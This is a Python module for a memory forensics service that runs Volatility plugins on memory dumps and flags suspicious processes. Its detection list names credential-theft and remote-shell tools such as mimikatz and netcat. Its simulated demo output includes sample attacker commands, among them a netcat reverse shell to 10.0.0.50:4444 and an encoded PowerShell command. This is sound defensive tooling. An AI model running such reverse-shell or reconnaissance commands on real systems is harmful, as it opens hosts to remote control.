"""
ForensiX - Memory Forensics Service
Volatility integration for memory dump analysis
"""
import os
import json
import subprocess
import logging
import re
from typing import Dict, Any, List, Optional
from datetime import datetime

logger = logging.getLogger(__name__)


class MemoryForensicsService:
    """Memory forensics using Volatility framework."""

    VOLATILITY_PLUGINS = [
        "windows.pslist", "windows.pstree", "windows.dlllist",
        "windows.handles", "windows.malfind", "windows.netscan",
        "windows.cmdline", "windows.filescan", "windows.dumpfiles",
        "linux.pslist", "linux.bash", "linux.netstat",
        "mac.pslist", "mac.bash",
    ]

    def __init__(self):
        self.vol_path = self._find_volatility()

    def _find_volatility(self) -> Optional[str]:
        """Find Volatility installation."""
        for path in ["vol", "vol.py", "volatility", "volatility3", "/usr/bin/vol"]:
            try:
                result = subprocess.run(
                    [path, "--help"], capture_output=True, timeout=5
                )
                if result.returncode in [0, 1, 2]:
                    logger.info(f"Volatility found at: {path}")
                    return path
            except (FileNotFoundError, subprocess.TimeoutExpired):
                continue
        logger.warning("Volatility not found - using simulated analysis")
        return None

    def _run_plugin(self, dump_path: str, plugin: str, extra_args: List[str] = None) -> Dict[str, Any]:
        """Run a Volatility plugin and return parsed output."""
        if not self.vol_path:
            return self._simulate_plugin(plugin)

        cmd = [self.vol_path, "-f", dump_path, plugin]
        if extra_args:
            cmd.extend(extra_args)
        cmd.extend(["--output", "json"])

        try:
            result = subprocess.run(
                cmd, capture_output=True, text=True, timeout=120
            )
            if result.returncode == 0:
                try:
                    data = json.loads(result.stdout)
                    return {"success": True, "data": data, "plugin": plugin}
                except json.JSONDecodeError:
                    return {"success": True, "data": result.stdout, "plugin": plugin, "raw": True}
            else:
                return {"success": False, "error": result.stderr, "plugin": plugin}
        except subprocess.TimeoutExpired:
            return {"success": False, "error": "Plugin timed out (120s)", "plugin": plugin}
        except Exception as e:
            return {"success": False, "error": str(e), "plugin": plugin}

    def analyze_processes(self, dump_path: str) -> Dict[str, Any]:
        """Extract process list from memory dump."""
        result = self._run_plugin(dump_path, "windows.pslist")
        
        if result.get("success") and not result.get("raw"):
            data = result.get("data", {})
            rows = data.get("rows", []) if isinstance(data, dict) else []
            processes = []
            for row in rows:
                processes.append({
                    "pid": row[0] if row else None,
                    "ppid": row[1] if len(row) > 1 else None,
                    "name": row[2] if len(row) > 2 else "Unknown",
                    "start_time": str(row[3]) if len(row) > 3 else None,
                    "threads": row[4] if len(row) > 4 else 0,
                    "handles": row[5] if len(row) > 5 else 0,
                })
            return {"processes": processes, "count": len(processes)}
        
        return self._simulate_plugin("pslist")

    def analyze_network_connections(self, dump_path: str) -> Dict[str, Any]:
        """Extract network connections from memory."""
        result = self._run_plugin(dump_path, "windows.netscan")
        
        if result.get("success"):
            return result
        
        return self._simulate_plugin("netscan")

    def detect_injected_code(self, dump_path: str) -> Dict[str, Any]:
        """Detect code injection using malfind."""
        result = self._run_plugin(dump_path, "windows.malfind")
        
        if result.get("success"):
            return result
        
        return self._simulate_plugin("malfind")

    def extract_command_history(self, dump_path: str) -> Dict[str, Any]:
        """Extract command line history from memory."""
        result = self._run_plugin(dump_path, "windows.cmdline")
        
        if result.get("success"):
            return result
        
        return self._simulate_plugin("cmdline")

    def analyze_dlls(self, dump_path: str) -> Dict[str, Any]:
        """Analyze loaded DLLs from all processes."""
        result = self._run_plugin(dump_path, "windows.dlllist")
        
        if result.get("success"):
            return result
        
        return self._simulate_plugin("dlllist")

    def full_memory_analysis(self, dump_path: str) -> Dict[str, Any]:
        """Run comprehensive memory forensics analysis."""
        logger.info(f"Starting full memory analysis: {dump_path}")
        start_time = datetime.now()

        results = {
            "dump_path": dump_path,
            "analysis_time": start_time.isoformat(),
            "file_size": os.path.getsize(dump_path),
        }

        # Detect OS profile
        results["os_profile"] = self._detect_profile(dump_path)

        # Run key plugins
        results["processes"] = self.analyze_processes(dump_path)
        results["network_connections"] = self.analyze_network_connections(dump_path)
        results["injected_code"] = self.detect_injected_code(dump_path)
        results["command_history"] = self.extract_command_history(dump_path)

        # Generate suspicious process indicators
        results["suspicious_processes"] = self._detect_suspicious_processes(
            results["processes"].get("processes", [])
        )

        duration = (datetime.now() - start_time).total_seconds()
        results["duration_seconds"] = round(duration, 2)
        results["volatility_available"] = self.vol_path is not None

        return results

    def _detect_profile(self, dump_path: str) -> Dict[str, Any]:
        """Try to detect OS profile from memory dump."""
        # Check for Windows signatures
        try:
            with open(dump_path, "rb") as f:
                header = f.read(4096)

            os_hints = {}
            windows_strings = [b"Windows", b"NTOSKRNL", b"ntoskrnl", b"SYSTEM\\ControlSet"]
            linux_strings = [b"Linux version", b"BOOT_IMAGE", b"/vmlinuz"]
            mac_strings = [b"Darwin Kernel", b"Mac OS X"]

            for s in windows_strings:
                if s in header:
                    os_hints["windows"] = True
                    break
            for s in linux_strings:
                if s in header:
                    os_hints["linux"] = True
                    break
            for s in mac_strings:
                if s in header:
                    os_hints["macos"] = True
                    break

            if os_hints.get("windows"):
                profile = "Windows (detected)"
            elif os_hints.get("linux"):
                profile = "Linux (detected)"
            elif os_hints.get("macos"):
                profile = "macOS (detected)"
            else:
                profile = "Unknown OS"

            return {"profile": profile, "hints": os_hints, "detection_method": "header_analysis"}
        except Exception as e:
            return {"profile": "Detection failed", "error": str(e)}

    def _detect_suspicious_processes(self, processes: List[Dict]) -> List[Dict[str, Any]]:
        """Identify suspicious processes from process list."""
        suspicious = []
        
        # Known legitimate system processes and their expected parents
        KNOWN_PROCESSES = {
            "system": None,
            "smss.exe": "system",
            "csrss.exe": "smss.exe",
            "wininit.exe": "smss.exe",
            "winlogon.exe": "smss.exe",
            "services.exe": "wininit.exe",
            "lsass.exe": "wininit.exe",
            "svchost.exe": "services.exe",
            "explorer.exe": "userinit.exe",
        }

        MALWARE_INDICATORS = [
            "nc.exe", "netcat", "mimikatz", "meterpreter", "psexec",
            "procdump", "wce.exe", "fgdump", "pwdump", "beacon",
            "cobalt", "empire", "powersploit",
        ]

        process_names = [p.get("name", "").lower() for p in processes]

        for proc in processes:
            name = proc.get("name", "").lower()
            flags = []

            # Check for known malware tools
            for mal in MALWARE_INDICATORS:
                if mal in name:
                    flags.append(f"Known malware tool: {mal}")

            # Check for masquerading (typo-squatting)
            for legit in KNOWN_PROCESSES:
                if legit != name and self._edit_distance(name, legit) == 1:
                    flags.append(f"Possible masquerading as '{legit}'")

            # Unusual spawning
            if name == "cmd.exe" and proc.get("ppid"):
                flags.append("Command shell spawned - review parent process")

            if name == "powershell.exe":
                flags.append("PowerShell execution detected - check cmdline")

            if flags:
                suspicious.append({**proc, "flags": flags, "risk_level": "high" if len(flags) > 1 else "medium"})

        return suspicious

    def _edit_distance(self, s1: str, s2: str) -> int:
        """Calculate Levenshtein edit distance."""
        if len(s1) > len(s2):
            s1, s2 = s2, s1
        distances = range(len(s1) + 1)
        for i2, c2 in enumerate(s2):
            distances_ = [i2 + 1]
            for i1, c1 in enumerate(s1):
                if c1 == c2:
                    distances_.append(distances[i1])
                else:
                    distances_.append(1 + min(distances[i1], distances[i1 + 1], distances_[-1]))
            distances = distances_
        return distances[-1]

    def _simulate_plugin(self, plugin: str) -> Dict[str, Any]:
        """Simulated Volatility output for demo/testing."""
        simulations = {
            "pslist": {
                "processes": [
                    {"pid": 4, "ppid": 0, "name": "System", "threads": 128, "handles": 1234, "start_time": "2024-01-15 08:00:00"},
                    {"pid": 344, "ppid": 4, "name": "smss.exe", "threads": 2, "handles": 32, "start_time": "2024-01-15 08:00:01"},
                    {"pid": 512, "ppid": 344, "name": "csrss.exe", "threads": 12, "handles": 456, "start_time": "2024-01-15 08:00:02"},
                    {"pid": 556, "ppid": 344, "name": "wininit.exe", "threads": 3, "handles": 78, "start_time": "2024-01-15 08:00:02"},
                    {"pid": 620, "ppid": 556, "name": "services.exe", "threads": 6, "handles": 234, "start_time": "2024-01-15 08:00:03"},
                    {"pid": 628, "ppid": 556, "name": "lsass.exe", "threads": 7, "handles": 567, "start_time": "2024-01-15 08:00:03"},
                    {"pid": 780, "ppid": 620, "name": "svchost.exe", "threads": 14, "handles": 890, "start_time": "2024-01-15 08:00:04"},
                    {"pid": 1204, "ppid": 620, "name": "svchost.exe", "threads": 8, "handles": 345, "start_time": "2024-01-15 08:00:05"},
                    {"pid": 1456, "ppid": 1024, "name": "explorer.exe", "threads": 38, "handles": 1234, "start_time": "2024-01-15 08:01:00"},
                    {"pid": 2048, "ppid": 1456, "name": "powershell.exe", "threads": 5, "handles": 234, "start_time": "2024-01-15 09:15:00"},
                    {"pid": 2304, "ppid": 2048, "name": "cmd.exe", "threads": 1, "handles": 56, "start_time": "2024-01-15 09:16:00"},
                    {"pid": 2560, "ppid": 2304, "name": "nc.exe", "threads": 2, "handles": 12, "start_time": "2024-01-15 09:16:30"},
                ],
                "count": 12
            },
            "netscan": {
                "connections": [
                    {"protocol": "TCPv4", "local": "192.168.1.100:49230", "foreign": "104.21.0.1:443", "state": "ESTABLISHED", "pid": 1204, "process": "svchost.exe"},
                    {"protocol": "TCPv4", "local": "192.168.1.100:49231", "foreign": "8.8.8.8:53", "state": "CLOSE_WAIT", "pid": 780, "process": "svchost.exe"},
                    {"protocol": "TCPv4", "local": "192.168.1.100:4444", "foreign": "10.0.0.50:54321", "state": "ESTABLISHED", "pid": 2560, "process": "nc.exe"},
                    {"protocol": "UDPv4", "local": "0.0.0.0:5355", "foreign": "*:*", "state": "LISTENING", "pid": 780, "process": "svchost.exe"},
                ],
                "note": "Simulated output - Volatility not installed"
            },
            "malfind": {
                "injections": [
                    {"pid": 2560, "process": "nc.exe", "address": "0x01d00000", "vad_tag": "VadS", "protection": "PAGE_EXECUTE_READWRITE", "hexdump": "4d5a9000 03000000 04000000 ffff0000"},
                    {"pid": 2048, "process": "powershell.exe", "address": "0x02a00000", "vad_tag": "VadS", "protection": "PAGE_EXECUTE_READWRITE", "hexdump": "6864010a 00ffd533 c0648b40 308b400c"},
                ],
                "count": 2,
                "note": "Simulated output"
            },
            "cmdline": {
                "commands": [
                    {"pid": 2048, "process": "powershell.exe", "cmdline": 'powershell.exe -EncodedCommand JABjAD0ATgBlAHcA...'},
                    {"pid": 2304, "process": "cmd.exe", "cmdline": "cmd.exe /c whoami && net user"},
                    {"pid": 2560, "process": "nc.exe", "cmdline": "nc.exe -e cmd.exe 10.0.0.50 4444"},
                ],
                "note": "Simulated output"
            },
            "dlllist": {
                "dlls": [
                    {"pid": 2560, "process": "nc.exe", "dll": "C:\\Windows\\System32\\ntdll.dll", "base": "0x77700000"},
                    {"pid": 2560, "process": "nc.exe", "dll": "C:\\Windows\\System32\\kernel32.dll", "base": "0x76c00000"},
                ],
                "note": "Simulated output"
            },
        }
        
        plugin_key = plugin.split(".")[-1]
        return simulations.get(plugin_key, {"data": [], "note": f"Plugin {plugin} simulated"})


memory_service = MemoryForensicsService()
